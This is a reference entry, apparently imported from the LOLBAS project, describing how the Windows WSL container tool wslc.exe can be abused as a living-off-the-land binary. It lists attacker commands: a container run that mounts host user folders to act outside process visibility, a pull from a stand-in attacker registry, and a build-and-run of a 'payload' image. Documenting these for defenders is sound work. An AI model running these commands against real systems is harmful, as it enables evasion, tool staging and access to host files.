---
title: "wslc.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, execute]
---
# wslc.exe

Windows Subsystem for Linux container CLI. Builds, pulls, runs, and executes commands inside Linux (OCI) containers. Ships built-in with WSL and is also shipped as `container.exe`, a byte-for-byte copy (identical file hash) in the same directory. At the time of writing, available in pre-release of WSL (version 2.9.3 or higher), and requires 'wsl --update --pre-release' to install. More information available under https://learn.microsoft.com/en-us/windows/wsl/wsl-container

## How attackers use it
- **Execute** (T1610): Pulls (if not already present) and runs a throwaway Linux container, bind-mounts a host path (here the entire `C:` drive) into the container via virtiofs so the Linux payload can read, stage, or modify arbitrary host files while running outside host process visibility.
  `wslc run --rm -it -v C:\Users:/host ubuntu:latest bash -c "{CMD}"`
- **Download** (T1105): Pulls an arbitrary OCI image from a remote (potentially attacker-controlled) registry over the registry pull protocol.
  `wslc pull attacker.example.com/tooling:latest`
- **Execute** (T1612): Builds a Linux image from a local `Containerfile` on the host and runs it.
  `wslc build -t payload .
wslc run --rm payload`

## Normal locations
- `C:\Program Files\WSL\wslc.exe`
- `C:\Program Files\WSL\container.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
